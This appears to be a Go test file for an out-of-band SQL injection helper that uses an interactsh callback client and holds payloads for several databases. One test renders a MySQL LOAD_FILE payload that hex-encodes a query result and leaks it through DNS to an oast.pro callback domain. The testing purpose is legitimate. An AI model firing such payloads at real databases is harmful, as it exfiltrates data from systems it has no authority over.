package oast

import (
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

// fakeInteractsh implements just enough of the interactsh protocol to prove the
// client's registration and hybrid-decryption path is correct.
type fakeInteractsh struct {
	pub      *rsa.PublicKey
	aesKey   []byte
	messages []Interaction
}

func (f *fakeInteractsh) handler(t *testing.T) http.Handler {
	mux := http.NewServeMux()
	mux.HandleFunc("/register", func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			PublicKey string `json:"public-key"`
		}
		if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
			t.Errorf("register: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		raw, err := base64.StdEncoding.DecodeString(body.PublicKey)
		if err != nil {
			t.Errorf("register: bad base64: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		blk, _ := pem.Decode(raw)
		if blk == nil {
			t.Error("register: public key was not PEM")
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		key, err := x509.ParsePKIXPublicKey(blk.Bytes)
		if err != nil {
			t.Errorf("register: parse key: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		f.pub = key.(*rsa.PublicKey)
		w.WriteHeader(http.StatusOK)
	})
	mux.HandleFunc("/poll", func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Query().Get("id") == "" || r.URL.Query().Get("secret") == "" {
			t.Error("poll: missing id/secret")
		}
		wrapped, err := rsa.EncryptOAEP(sha256.New(), rand.Reader, f.pub, f.aesKey, nil)
		if err != nil {
			t.Fatalf("poll: wrap key: %v", err)
		}
		out := struct {
			Data   []string `json:"data"`
			AESKey string   `json:"aes_key"`
		}{AESKey: base64.StdEncoding.EncodeToString(wrapped)}
		for _, msg := range f.messages {
			plain, _ := json.Marshal(msg)
			block, _ := aes.NewCipher(f.aesKey)
			buf := make([]byte, aes.BlockSize+len(plain))
			iv := buf[:aes.BlockSize]
			if _, err := io.ReadFull(rand.Reader, iv); err != nil {
				t.Fatal(err)
			}
			// interactsh encrypts with AES-CTR. The fake server used CFB here,
			// which matched the client's (wrong) reading and let a protocol bug
			// pass the suite while every real callback was dropped.
			cipher.NewCTR(block, iv).XORKeyStream(buf[aes.BlockSize:], plain)
			out.Data = append(out.Data, base64.StdEncoding.EncodeToString(buf))
		}
		json.NewEncoder(w).Encode(out)
	})
	return mux
}

func TestRegisterAndPoll(t *testing.T) {
	key := make([]byte, 32)
	if _, err := io.ReadFull(rand.Reader, key); err != nil {
		t.Fatal(err)
	}
	fake := &fakeInteractsh{aesKey: key, messages: []Interaction{{
		Protocol: "dns", UniqueID: "abc", FullID: "s1x.abc.example",
		QType: "A", RemoteAddress: "203.0.113.7", Timestamp: "2026-01-01T00:00:00Z",
	}}}
	srv := httptest.NewTLSServer(fake.handler(t))
	defer srv.Close()

	client := srv.Client()
	client.Timeout = 5 * time.Second
	c, err := New(context.Background(), strings.TrimPrefix(srv.URL, "https://"), "", client)
	if err != nil {
		t.Fatalf("register: %v", err)
	}
	if !strings.HasSuffix(c.Domain(), strings.TrimPrefix(srv.URL, "https://")) {
		t.Fatalf("unexpected domain %q", c.Domain())
	}
	if len(c.Domain()) < 33 {
		t.Fatalf("correlation domain too short: %q", c.Domain())
	}

	got, err := c.Poll(context.Background())
	if err != nil {
		t.Fatalf("poll: %v", err)
	}
	if len(got) != 1 || got[0].FullID != "s1x.abc.example" {
		t.Fatalf("decryption failed: %+v", got)
	}

	// The same interaction must not be reported twice.
	again, err := c.Poll(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if len(again) != 0 {
		t.Fatalf("duplicate interaction returned: %+v", again)
	}
	if len(c.All()) != 1 {
		t.Fatalf("All() = %d interactions", len(c.All()))
	}
}

func TestSubdomainLabelling(t *testing.T) {
	c := NewStatic("abc.oast.pro")
	if !c.Static() {
		t.Fatal("expected a static client")
	}
	if got := c.Subdomain("S1X"); got != "s1x.abc.oast.pro" {
		t.Fatalf("got %q", got)
	}
	if got := c.Subdomain("bad_label!"); got != "badlabel.abc.oast.pro" {
		t.Fatalf("label not sanitised: %q", got)
	}
	if got := c.Subdomain(""); got != "abc.oast.pro" {
		t.Fatalf("got %q", got)
	}
	// A static client has nothing to poll and must not error.
	if got, err := c.Poll(context.Background()); err != nil || got != nil {
		t.Fatalf("static poll: %v %v", got, err)
	}
}

func TestRenderPayload(t *testing.T) {
	got := Render(`AND (SELECT LOAD_FILE(CONCAT('\\\\',(SELECT HEX([QUERY])),'.[OOBDOMAIN]\\a')))`,
		"s1x.abc.oast.pro", "database()", "1")
	if strings.Contains(got, "[OOBDOMAIN]") || strings.Contains(got, "[QUERY]") {
		t.Fatalf("tokens left unrendered: %q", got)
	}
	if !strings.Contains(got, "s1x.abc.oast.pro") || !strings.Contains(got, "database()") {
		t.Fatalf("substitution wrong: %q", got)
	}
}

func TestVectorsCoverEveryDBMS(t *testing.T) {
	for _, dbms := range []string{"MySQL", "Microsoft SQL Server", "PostgreSQL", "Oracle"} {
		v := For(dbms)
		if len(v) == 0 {
			t.Fatalf("no OOB vectors for %s", dbms)
		}
		for _, p := range v {
			if !strings.Contains(p.Vector, TokDomain) {
				t.Fatalf("%s vector %q has no callback domain", dbms, p.Title)
			}
			if p.Requires == "" {
				t.Fatalf("%s vector %q does not state its prerequisites", dbms, p.Title)
			}
		}
	}
	if len(For("")) < 10 {
		t.Fatal("expected the full vector set for an unknown DBMS")
	}
}
